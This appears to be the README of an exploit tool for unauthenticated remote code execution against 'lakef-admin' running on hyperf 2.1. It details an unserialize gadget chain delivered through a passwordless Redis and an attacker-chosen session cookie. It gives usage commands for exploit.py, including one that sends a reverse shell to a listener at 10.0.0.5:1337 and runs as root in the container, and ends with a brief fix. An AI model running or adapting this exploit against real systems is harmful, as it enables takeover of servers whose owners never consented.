# lakef-rce

rce for lakef-admin (lakef/server-log) on hyperf 2.1, deployed per their
docs. tested on their docker setup, php 7.4, stock install.

hyperf 2.1's session handler reads the session value from redis and runs
@unserialize() on it with no allowed_classes. the session id is whatever
40-char string you send in the HYPERF_SESSION_ID cookie, so you pick the
redis key yourself. no key guessing, no user ids.

their deployment docs publish redis with no password (docs/docker/
docker-compose.yml, requirepass commented out), which is the delivery.

gadget is two nested monolog 2.x FingersCrossedHandler objects. records
are plain arrays in monolog 2, so the command sits in the last value of
the record array and processors ['end', 'system'] pass it to system().
no object cycles, the destructor chain runs during the session read.

usage:

    python3 exploit.py -t host:9501 -r host:6379 --listener 10.0.0.5:1337
    python3 exploit.py -t host:9501 -r host:6379 --cmd id

no credentials, no user interaction. the shell is whatever user the
server runs as, root in their container.

fix: unserialize with allowed_classes=[] in the session handler, stop
publishing redis in the deployment docs.
